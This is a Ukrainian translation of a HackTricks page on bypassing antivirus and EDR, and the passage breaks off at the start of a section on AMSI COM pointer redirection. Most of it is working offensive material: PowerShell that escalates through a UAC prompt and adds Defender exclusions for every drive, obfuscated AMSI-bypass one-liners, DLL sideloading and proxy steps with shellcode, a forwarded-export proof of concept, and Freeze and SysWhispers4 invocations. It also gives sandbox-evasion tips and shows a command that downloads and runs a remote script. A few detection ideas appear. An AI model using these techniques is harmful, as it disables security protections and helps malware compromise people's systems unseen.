# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Обхід антивірусів (AV)

{{#include ../banners/hacktricks-training.md}}

**Цю сторінку спочатку написав** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Зупинка Defender

- [defendnot](https://github.com/es3n1n/defendnot): інструмент для зупинки роботи Windows Defender.
- [no-defender](https://github.com/es3n1n/no-defender): інструмент для зупинки роботи Windows Defender, що імітує інший антивірус.
- [Вимкнути Defender, якщо у вас є права адміністратора](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Приманка UAC у стилі інсталятора перед втручанням у роботу Defender

Публічні завантажувачі, що маскуються під чіти для ігор, часто постачаються як непідписані інсталятори Node.js/Nexe, які спочатку **просять користувача надати підвищені права** і лише після цього знешкоджують Defender. Схема проста:

1. Перевірити наявність прав адміністратора за допомогою `net session`. Команда виконується успішно, лише якщо її запуск має права адміністратора, тож невдача означає, що завантажувач працює від імені звичайного користувача.
2. Негайно перезапустити себе з дієсловом `RunAs`, щоб викликати очікуваний запит UAC на підтвердження, зберігши початковий командний рядок.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Жертви вже вважають, що встановлюють «зламане» програмне забезпечення, тому зазвичай погоджуються на запит, надаючи шкідливому ПЗ права, необхідні для зміни політики Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Загальні винятки `MpPreference` для кожної літери диска

Отримавши підвищені права, ланцюжки на кшталт GachiLoader не вимикають службу безпосередньо, а максимально збільшують сліпі зони Defender. Спочатку завантажувач завершує роботу графічного сторожового процесу (`taskkill /F /IM SecHealthUI.exe`), а потім додає **надзвичайно широкі винятки** , через які профілі всіх користувачів, системні каталоги та знімні диски неможливо сканувати:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Ключові спостереження:

- Цикл обходить усі підключені файлові системи (D:\, E:\, USB-накопичувачі тощо), тож **будь-яке майбутнє корисне навантаження, розміщене будь-де на диску, ігноруватиметься**.
- Виняток для розширення `.sys` передбачає майбутні дії: зловмисники залишають собі можливість згодом завантажити непідписані драйвери, не втручаючись знову в роботу Defender.
- Усі зміни вносяться до `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, що дає змогу наступним етапам перевіряти збереження винятків або розширювати їх без повторного виклику UAC.

Оскільки служба Defender не зупиняється, поверхневі перевірки стану й надалі показують «антивірус активний», хоча перевірка в реальному часі ніколи не охоплює ці шляхи.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Методологія обходу AV**

Нині антивіруси використовують різні методи, щоб перевірити, чи є файл шкідливим: статичне виявлення, динамічний аналіз, а в просунутіших EDR-системах — поведінковий аналіз.

### <span class="translation-source-anchor" id="static-detection"></span>**Статичне виявлення**

Статичне виявлення здійснюється шляхом пошуку відомих шкідливих рядків або послідовностей байтів у двійковому файлі чи скрипті, а також вилучення інформації безпосередньо з файлу (наприклад, опису файлу, назви компанії, цифрових підписів, піктограми, контрольної суми тощо). Це означає, що використання відомих загальнодоступних інструментів підвищує ймовірність викриття, адже їх, імовірно, уже проаналізували та позначили як шкідливі. Є кілька способів обійти такий тип виявлення:

- **Шифрування**

Якщо зашифрувати бінарний файл, антивірус не зможе виявити вашу програму, але для розшифрування та запуску програми в пам’яті знадобиться певний завантажувач.

- **Обфускація**

Іноді достатньо змінити кілька рядків у бінарному файлі або скрипті, щоб обійти антивірус, але залежно від того, що саме ви намагаєтеся обфускувати, це може забрати багато часу.

- **Власні інструменти**

Якщо ви розробляєте власні інструменти, відомих шкідливих сигнатур не буде, але це потребує багато часу та зусиль.

> [!TIP]
> Для перевірки на статичне виявлення Windows Defender добре підходить [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Він поділяє файл на кілька сегментів, а потім просить Defender просканувати кожен із них окремо, щоб визначити, які саме рядки або байти у вашому бінарному файлі позначено як підозрілі.

Наполегливо раджу переглянути цей [плейлист на YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) про практичні способи обходу антивірусів.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Офлайн-тестування PE-ознак для статичних класифікаторів

Байти упакованого або зашифрованого корисного навантаження — лише один із вхідних параметрів статичного класифікатора. EMBER2024 виділяє ознаки PE-файлів, зокрема імпорти, експорти, секції, заголовки та дані Authenticode.<sup>[[48]](#references)</sup> В одному експерименті із завантажувачем додавання 141 імпорту, що виглядав нешкідливим, знизило оцінку шкідливості EMBER2024 на 93%, тоді як пов’язані зі шкідливим ПЗ імпорти підвищили її. Цей результат стосується саме цієї моделі та цих зразків і не є надійним способом обходу певного продукту AV/EDR.<sup>[[50]](#references)</sup>

Для авторизованого тестування завантажувача залишайте корисне навантаження та шлях виконання незмінними, змінюйте в кожному варіанті лише одну заплановану змінну збирання й порівнюйте оцінки офлайн. Перевіряйте отримані PE-ознаки, оскільки зміна збирання може впливати на кілька груп ознак.<sup>[[49]](#references)[[50]](#references)</sup> Щоб потрібні імпорти залишалися в IAT, викликайте вибрані Win32 API з доступного для виконання коду. Змінюйте добір API та розподіляйте місця викликів між збірками, замість того щоб створювати фіксовану функцію маскування, яка може стати сигнатурою. В експерименті також повідомлялося про нижчі оцінки за наявності дійсного підпису коду, записів експорту та більшої кількості функцій, що збільшують `.pdata`; недійсний підпис майже не впливав, а вплив на `.pdata` був незначним.<sup>[[50]](#references)</sup>

Пакет `thrember` забезпечує виділення ознак і містить еталонні моделі. Після встановлення виконайте `thrember.download_models("models")`, указавши наявний каталог `models`, а потім запустіть оцінювач із його батьківського каталогу: допоміжна функція завантаження змінює поточний робочий каталог. Класифікатор PE може оцінити каталог зі збірками, не надсилаючи їх до сервісу сканування:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Під час порівняння використовуйте незмінні версії моделі та засобу виділення ознак. Нижча офлайн-оцінка лише показує, як цей класифікатор реагує на змінений бінарний файл; вона не доводить, що вдалося обійти поведінковий аналіз, емуляцію, або іншу модель постачальника.<sup>[[49]](#references)[[50]](#references)</sup> Щодо [поліморфізму між збірками та маскування зовнішнього бінарного файла у віртуалізованих корисних навантаженнях](virtualized-payload-execution.md#camouflaging-the-outer-go-executable) дивіться окрему модель виконання.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Динамічний аналіз**

Динамічний аналіз — це коли антивірус запускає ваш бінарний файл у пісочниці та стежить за шкідливою активністю (наприклад, спробами розшифрувати й прочитати паролі у вашому браузері, створенням мінідампа LSASS тощо). Ця частина може бути дещо складнішою, але ось кілька способів обійти пісочниці.

- **Затримка перед виконанням** Залежно від реалізації, це може бути чудовим способом обійти динамічний аналіз антивіруса. Антивіруси мають дуже мало часу на перевірку файлів, щоб не переривати роботу користувача, тому тривалі затримки можуть завадити аналізу бінарних файлів. Проблема в тому, що багато антивірусних пісочниць можуть просто пропускати затримку — залежно від того, як саме її реалізовано.
- **Перевірка ресурсів комп’ютера** Зазвичай пісочниці мають дуже обмежені ресурси (наприклад, < 2 ГБ оперативної пам’яті), інакше вони могли б сповільнювати роботу комп’ютера користувача. Тут також можна проявити креативність: наприклад, перевіряти температуру процесора або навіть швидкість обертання вентиляторів — у пісочниці реалізовано не все.
- **Перевірки, специфічні для комп’ютера** Якщо ви хочете націлитися на користувача, чия робоча станція приєднана до домену «contoso.local», можна перевірити домен комп’ютера й порівняти його із заданим. Якщо він не збігається, програма може завершити роботу.

Виявляється, ім’я комп’ютера в пісочниці Microsoft Defender — HAL9TH. Тож перед активацією шкідливої програми можна перевірити ім’я комп’ютера: якщо воно збігається з HAL9TH, це означає, що ви перебуваєте в пісочниці Defender, і програма може завершити роботу.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>джерело: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Ще кілька справді корисних порад від [@mgeeky](https://twitter.com/mariuszbit) щодо обходу пісочниць

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord Red Team VX</a> канал #malware-dev</p></figcaption></figure>

Як ми вже казали в цій публікації, **публічні інструменти** зрештою **виявлятимуть**, тож варто запитати себе:

Наприклад, якщо ви хочете створити дамп LSASS, **чи справді вам потрібно використовувати mimikatz**? Чи можна скористатися іншим, менш відомим проєктом, який також створює дамп LSASS?

Імовірно, правильна відповідь — останній варіант. Якщо взяти mimikatz як приклад, це, мабуть, один із найбільш виявлюваних антивірусами й EDR-системами зразків шкідливого ПЗ, якщо не найбільш виявлюваний. Сам проєкт чудовий, але обійти з його допомогою антивіруси — справжній головний біль. Тож просто шукайте альтернативи для досягнення своєї мети.

> [!TIP]
> Модифікуючи свої корисні навантаження для ухилення від виявлення, обов’язково **вимкніть автоматичне надсилання зразків** у Defender і, будь ласка, серйозно: **НЕ ЗАВАНТАЖУЙТЕ ЇХ НА VIRUSTOTAL** , якщо хочете й надалі уникати виявлення. Якщо ви хочете перевірити, чи виявляє певний антивірус ваше корисне навантаження, встановіть його на віртуальну машину, спробуйте вимкнути автоматичне надсилання зразків і тестуйте там, доки не будете задоволені результатом.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE проти DLL

Коли це можливо, завжди **надавайте перевагу DLL для ухилення від виявлення**. З мого досвіду, DLL-файли зазвичай **виявляють значно рідше** й аналізують рідше, тож у деяких випадках це дуже простий спосіб уникнути виявлення (звісно, якщо ваше корисне навантаження можна запустити як DLL).

Як видно на цьому зображенні, рівень виявлення DLL-корисного навантаження Havoc на antiscan.me становить 4/26, тоді як для EXE-корисного навантаження — 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>Порівняння звичайного EXE-корисного навантаження Havoc зі звичайним DLL-корисним навантаженням на antiscan.me</p></figcaption></figure>

Тепер покажемо кілька прийомів, які допоможуть зробити DLL-файли ще непомітнішими.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>Підміна та проксіювання DLL

**Підміна DLL** використовує порядок пошуку DLL завантажувачем: для цього в одному каталозі розміщують і цільову програму, і шкідливе навантаження.

За допомогою [Siofra](https://github.com/Cybereason/siofra) та наведеного нижче скрипту PowerShell можна знайти програми, вразливі до підміни DLL:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Ця команда виведе список програм, уразливих до DLL-перехоплення, у «C:\Program Files\\», а також файли DLL, які вони намагаються завантажити.

Наполегливо рекомендую вам **самостійно дослідити програми, уразливі до DLL-hijacking/side-loading**. За належного виконання цей метод досить непомітний, але якщо використовувати загальновідомі програми, придатні для DLL-side-loading, вас можуть легко викрити.

Якщо просто помістити шкідливу DLL із назвою, яку програма очікує завантажити, це не призведе до завантаження вашого пейлоада, оскільки програма очікує наявності в цій DLL певних функцій. Щоб розв’язати цю проблему, скористаємося іншим методом, який називається **проксіюванням/переспрямуванням DLL**.

**Проксіювання DLL** переспрямовує виклики програми з проксі-DLL (шкідливої DLL) до оригінальної DLL, зберігаючи функціональність програми та даючи змогу виконати ваш пейлоад.

Я використовуватиму проєкт [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) від [@flangvik](https://twitter.com/Flangvik/).

Ось кроки, яких я дотримувався:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Остання команда створить два файли: шаблон вихідного коду DLL і перейменовану оригінальну DLL.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Ось результати:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

І наш шеллкод (закодований за допомогою [SGN](https://github.com/EgeBalci/sgn)), і проксі-DLL мають рівень виявлення 0/26 на [antiscan.me](https://antiscan.me)! Я б назвав це успіхом.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Наполегливо **рекомендую** переглянути [запис трансляції S3cur3Th1sSh1t на Twitch](https://www.twitch.tv/videos/1644171543) про DLL-side-loading, а також [відео ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE), щоб докладніше дізнатися про те, що ми обговорили.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Зловживання переспрямованими експортами (ForwardSideLoading)

Модулі Windows PE можуть експортувати функції, які насправді є «переспрямуваннями»: замість адреси коду запис експорту містить рядок ASCII у форматі `TargetDll.TargetFunc`. Коли викликач шукає цей експорт, завантажувач Windows:

- Завантажує `TargetDll`, якщо її ще не завантажено.
- Знаходить у ній `TargetFunc`.

Важливі особливості:
- Якщо `TargetDll` є KnownDLL, її завантажують із захищеного простору імен KnownDLLs (наприклад, ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Якщо `TargetDll` не є KnownDLL, застосовується звичайний порядок пошуку DLL, який охоплює каталог модуля, що виконує переспрямування.

Це дає змогу застосувати непрямий примітив sideloading: знайти підписану DLL, яка експортує функцію, переспрямовану на ім’я модуля, що не є KnownDLL, а потім помістити поруч із цією підписаною DLL контрольовану зловмисником DLL із точно такою самою назвою, як у цільового модуля переспрямування. Коли викликається переспрямований експорт, завантажувач обробляє переспрямування та завантажує вашу DLL із того самого каталогу, виконуючи DllMain.<sup>[[13]](#references)</sup>

Приклад, зафіксований у Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll` не є KnownDLL, тому її шукають у звичайному порядку.

PoC (скопіюйте й вставте):
1) Скопіюйте підписану системну DLL до каталогу, доступного для запису.
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Помістіть шкідливу `NCRYPTPROV.dll` у той самий каталог. Для виконання коду достатньо мінімальної DllMain; щоб викликати DllMain, реалізовувати переспрямовану функцію не потрібно.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Запустіть форвард за допомогою підписаного LOLBin:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Спостережувана поведінка:
- rundll32 (підписаний) завантажує side-by-side `keyiso.dll` (підписану)
- Під час розв’язання `KeyIsoSetAuditingInterface` завантажувач переходить за форвардом до `NCRYPTPROV.SetAuditingInterface`
- Потім завантажувач завантажує `NCRYPTPROV.dll` з `C:\test` і виконує її `DllMain`
- Якщо `SetAuditingInterface` не реалізовано, помилка «відсутній API» з’явиться лише після того, як `DllMain` уже виконається

Поради для пошуку:
- Зосередьтеся на форварднутих експортах, у яких цільовий модуль не є KnownDLL. Список KnownDLL наведено в розділі `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Перелічити форварднуті експорти можна за допомогою таких інструментів:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Перегляньте перелік форвардерів для Windows 11, щоб знайти можливі варіанти: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ідеї щодо виявлення та захисту:
- Відстежуйте завантаження LOLBin (наприклад, rundll32.exe) підписаних DLL із несистемних шляхів із подальшим завантаженням із цього каталогу DLL, які не є KnownDLL і мають таку саму базову назву
- Сповіщайте про ланцюжки процесів і модулів на кшталт: `rundll32.exe` → несистемна `keyiso.dll` → `NCRYPTPROV.dll` у шляхах, доступних для запису користувачам
- Застосовуйте політики цілісності коду (WDAC/AppLocker) і забороняйте запис і виконання в каталогах програм

## <span class="translation-source-anchor" id="freeze"></span>[**Заморозити**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

За допомогою Freeze можна непомітно завантажувати й виконувати свій шелл-код.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ухилення — це нескінченна гра в кішки-мишки: те, що працює сьогодні, завтра можуть виявити. Тому не покладайтеся лише на один інструмент; за можливості спробуйте поєднувати кілька методів ухилення.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Прямі/непрямі системні виклики та визначення SSN (SysWhispers4)

EDR часто встановлюють **вбудовані перехоплювачі в режимі користувача** на заглушки системних викликів у `ntdll.dll`. Щоб обійти ці перехоплювачі, можна згенерувати заглушки **прямих** або **непрямих** системних викликів, які завантажують правильний **SSN** (номер системної служби) і переходять у режим ядра, не виконуючи перехоплену точку входу експорту.<sup>[[32]](#references)</sup>

**Варіанти виклику:**
- **Прямий (вбудований)**: вставте інструкцію `syscall`/`sysenter`/`SVC #0` у згенеровану заглушку (без звернення до експорту `ntdll`).
- **Непрямий**: перейдіть до наявного гаджета `syscall` усередині `ntdll`, щоб перехід до ядра виглядав так, ніби він походить із `ntdll` (корисно для ухилення від евристичного виявлення); **рандомізований непрямий** варіант вибирає гаджет із набору для кожного виклику.
- **Пошук сигнатури**: не зберігайте статичну послідовність опкодів `0F 05` на диску; визначайте послідовність системного виклику під час виконання.

**Стратегії визначення SSN, стійкі до перехоплень:**
- **FreshyCalls (сортування за VA)**: визначає SSN, сортуючи заглушки системних викликів за віртуальними адресами замість читання байтів заглушок.
- **SyscallsFromDisk**: відображає чистий `\KnownDlls\ntdll.dll`, зчитує SSN з його `.text`, а потім скасовує відображення (обходить усі перехоплення в пам’яті).
- **RecycledGate**: поєднує визначення SSN сортуванням за VA з перевіркою опкодів, якщо заглушка чиста; якщо її перехоплено, використовує визначення за VA.
- **Апаратна точка переривання**: встановлює DR0 на інструкцію `syscall` і використовує VEH для перехоплення SSN із `EAX` під час виконання, не аналізуючи перехоплені байти.

Приклад використання SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Під час аналізу експорту системних викликів у чистому x64-`ntdll` для отримання SSN враховуйте як `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`), так і ту саму послідовність із префіксом `F3 0F 1E FA` (`endbr64`). Останній варіант — заглушка з префіксом CET: парсер, який припускає, що SSN завжди розташований за фіксованим зсувом, пропустить її. Якщо ініціалізація непрямих системних викликів завершується помилкою, і завантажувач переходить до `GetProcAddress`, виклики через цей експорт можуть знову натрапити на перехоплення в режимі користувача.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Альтернативні експорти системних викликів у `tprtdll.dll`

У проєкті зазначено, що `tprtdll.dll` — це підписана Microsoft DLL, наявна в `C:\Windows\System32\` у Windows 11 збірки 26100 і новіших. Вона має окремі адреси коду від `ntdll.dll`, тож перехоплення, яке змінює лише точку входу системного виклику в `ntdll`, не змінює відповідну заглушку в `tprtdll`. На відміну від наведених вище методів визначення SSN, цей підхід завантажує `tprtdll.dll` і безпосередньо викликає доступний експорт `Nt*` або `Zw*` через `GetProcAddress`. Переконайтеся, що DLL і потрібні експорти існують, і використовуйте відповідні прототипи функцій NT.<sup>[[55]](#references)</sup>

PoC із самовпровадженням використовує `tprtdll!NtAllocateVirtualMemoryEx`, щоб виділити пам’ять RW, копіює байти за допомогою `memcpy` і змінює права доступу до області на RX за допомогою `tprtdll!ZwProtectVirtualMemory`, а запускає потік за допомогою `tprtdll!RtlCreateUserThread`.<sup>[[56]](#references)</sup> Варіанту з іншим процесом потрібен доступний дескриптор цільового процесу; для копіювання він використовує `WriteProcessMemory`.<sup>[[57]](#references)</sup> У переліку експортів проєкту немає `NtOpenProcess`, `NtWriteVirtualMemory` і `NtCreateThreadEx`, тож не для кожної операції впровадження можна використовувати альтернативний експорт.<sup>[[55]](#references)</sup>

PoC не доводить, що `RtlCreateUserThread` є заглушкою прямого системного виклику або що її внутрішні виклики оминають перехоплення `ntdll` лише тому, що експорт було отримано з `tprtdll`.<sup>[[56]](#references)</sup> У прикладі з іншим процесом також вбудовано адреси `WinExec` і `ExitThread`, отримані в процесі-інжекторі; для роботи корисного навантаження прикладу ці адреси мають бути дійсними в цільовому процесі.<sup>[[57]](#references)</sup>

Це обходить лише перехоплення, обмежені відповідними експортами `ntdll`; системні виклики й надалі можуть відстежуватися на рівні ядра.<sup>[[55]](#references)</sup> Щоб скористатися способом впровадження, який натомість уникає віддаленого запису та створення нових потоків, див. [Іменування потоків і перехоплення потоків в очікуванні](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI (інтерфейс сканування на наявність зловмисного програмного забезпечення)

AMSI створено для запобігання «[безфайловому зловмисному програмному забезпеченню](https://en.wikipedia.org/wiki/Fileless_malware)». Спочатку антивіруси могли сканувати лише **файли на диску**, тож, якби ви могли виконувати корисне навантаження **безпосередньо в пам’яті**, антивірус не зміг би цьому запобігти, оскільки не мав достатньої видимості.

Функцію AMSI інтегровано в такі компоненти Windows.

- Контроль облікових записів користувачів (UAC; підвищення рівня привілеїв для EXE, COM, MSI або встановлення ActiveX)
- PowerShell (сценарії, інтерактивне використання та динамічне обчислення коду)
- Windows Script Host (wscript.exe і cscript.exe)
- JavaScript і VBScript
- макроси Office VBA

Це дає антивірусним рішенням змогу перевіряти поведінку сценаріїв, надаючи їхній вміст у незашифрованому й незаплутаному вигляді.

Запуск `IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')` спричинить таке сповіщення в Windows Defender.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

Зверніть увагу, що до шляху до виконуваного файла, з якого запущено сценарій, додається префікс `amsi:` — у цьому випадку це powershell.exe

Ми не записували жодного файла на диск, але все одно нас виявили в пам’яті завдяки AMSI.

Крім того, починаючи з **.NET 4.8**, код C# також перевіряється через AMSI. Це стосується навіть `Assembly.Load(byte[])`, який завантажує код для виконання в пам’яті. Тому для виконання в пам’яті, якщо ви хочете обійти AMSI, рекомендується використовувати старіші версії .NET (наприклад, 4.7.2 або нижче).

Є кілька способів обійти AMSI:

- **Обфускація**

Оскільки AMSI переважно виявляє загрози за статичними ознаками, змінення сценаріїв, які ви намагаєтеся завантажити, може бути хорошим способом уникнути виявлення.

Однак AMSI здатна знімати обфускацію зі сценаріїв, навіть якщо вони мають кілька шарів, тож обфускація може бути невдалим рішенням — залежно від способу її застосування. Через це обхід не такий простий. Втім, іноді достатньо змінити назви кількох змінних — і все буде гаразд. Тож усе залежить від того, наскільки щось позначено як загрозу.

- **Обхід AMSI**

Оскільки AMSI реалізовано шляхом завантаження DLL у процес powershell (а також cscript.exe, wscript.exe тощо), її легко підробити навіть без привілеїв. Через цей недолік реалізації AMSI дослідники знайшли кілька способів уникнути сканування AMSI.

**Примусове виникнення помилки**

Якщо примусово спричинити збій ініціалізації AMSI (amsiInitFailed), сканування поточного процесу не розпочнеться. Спочатку про це повідомив [Matt Graeber](https://twitter.com/mattifestation), а Microsoft розробила сигнатуру, щоб запобігти широкому використанню цього методу.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Щоб зробити AMSI непридатною для використання в поточному процесі powershell, вистачило одного рядка коду powershell. Звісно, AMSI уже позначила цей рядок як загрозу, тож для застосування цього методу потрібні певні зміни.

Ось змінений метод обходу AMSI, який я взяв із цього [фрагмента коду на Github](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db).

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Майте на увазі: щойно ця публікація вийде, цей код, імовірно, позначать як загрозу. Тож якщо ви хочете залишитися непоміченими, не публікуйте код.

**Зміна пам’яті**

Цей метод спочатку виявив [@RastaMouse](https://twitter.com/_RastaMouse/). Він передбачає пошук адреси функції "AmsiScanBuffer" у amsi.dll (відповідає за сканування наданих користувачем даних) і її перезапис інструкціями, які повертають код E_INVALIDARG. У такий спосіб результат фактичного сканування дорівнюватиме 0, що інтерпретується як результат перевірки без виявлених загроз.

> [!TIP]
> Будь ласка, прочитайте [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/), щоб дізнатися більше.

Існує також багато інших методів обходу AMSI за допомогою PowerShell. Щоб дізнатися більше, перегляньте [**цю сторінку**](basic-powershell-for-pentesters/index.html#amsi-bypass) і [**цей репозиторій**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell).

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Підміна ScriptBlock у PowerShell за допомогою невідповідних вузлів AST

PowerShell `ScriptBlockAst` може поєднати **діапазон вихідного коду** одного розібраного блока з **виконуваним `EndBlock`** іншого.<sup>[[58]](#references)[[59]](#references)</sup> AMSI та журналювання блоків скриптів можуть отримати нешкідливий діапазон, тоді як PowerShell компілює підставлені інструкції.<sup>[[58]](#references)</sup> На відміну від наведених вище патчів `amsi.dll`, це не змінює AMSI.<sup>[[58]](#references)</sup> Невідповідність стосується створеного блока скрипту, а не наступних скриптів у процесі.<sup>[[58]](#references)</sup>

Наведений нижче нешкідливий приклад створює цю невідповідність і запускає результат. У діапазоні зазначено `Hello`; натомість скопійований кінцевий блок виконує `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Опубліковані фрагменти PowerShell створюють `$sb`, але **не** запускають його; щоб показати невідповідність у цьому окремому прикладі, потрібен `& $sb`. Невикористана ініціалізація `System.Net.WebClient` у них не є частиною механізму AST.<sup>[[59]](#references)[[60]](#references)</sup> Журналювання блоків скриптів може записувати оманливий текст, але журналювання модулів усе ще може виявити виконувані команди.<sup>[[58]](#references)[[60]](#references)</sup> Це не повний обхід журналювання. Окремий [приклад модуля PowerShell і визначення командлетів](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) має інші передумови.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Перенаправлення вказівника сканування AMSI COM замість патчінгу `AmsiScanBuffer`

